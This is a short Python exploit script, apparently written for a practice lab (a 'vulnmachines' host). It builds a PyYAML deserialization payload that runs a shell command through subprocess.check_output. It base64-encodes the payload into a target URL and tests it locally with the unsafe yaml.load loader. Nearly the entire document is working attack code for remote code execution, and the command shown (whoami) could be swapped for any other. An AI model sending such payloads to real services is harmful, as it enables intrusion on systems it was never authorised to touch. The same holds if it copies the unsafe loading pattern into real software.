#!/usr/bin/env python3
import yaml
import base64
import subprocess

# Payload that creates a dictionary with 'yaml' key containing the username
payload = """
!!python/object/apply:dict
args:
  - - yaml
    - !!python/object/apply:subprocess.check_output
      args:
        - whoami
"""

print("=== Final YAML Exploit ===")
print()
print("Payload:")
print(payload.strip())
encoded = base64.b64encode(payload.encode()).decode()
print(f"Base64: {encoded}")
print(f"URL: http://hackme2.vulnmachines.com:6500/vulnmachines/index?yaml={encoded}")
print("-" * 50)
print()

# Test the payload locally first
print("Testing payload locally:")
try:
    result = yaml.load(payload, Loader=yaml.Loader)
    print(f"Result: {result}")
    print(f"Type: {type(result)}")
    if isinstance(result, dict) and 'yaml' in result:
        print(f"Username: {result['yaml']}")
except Exception as e:
    print(f"Error: {e}")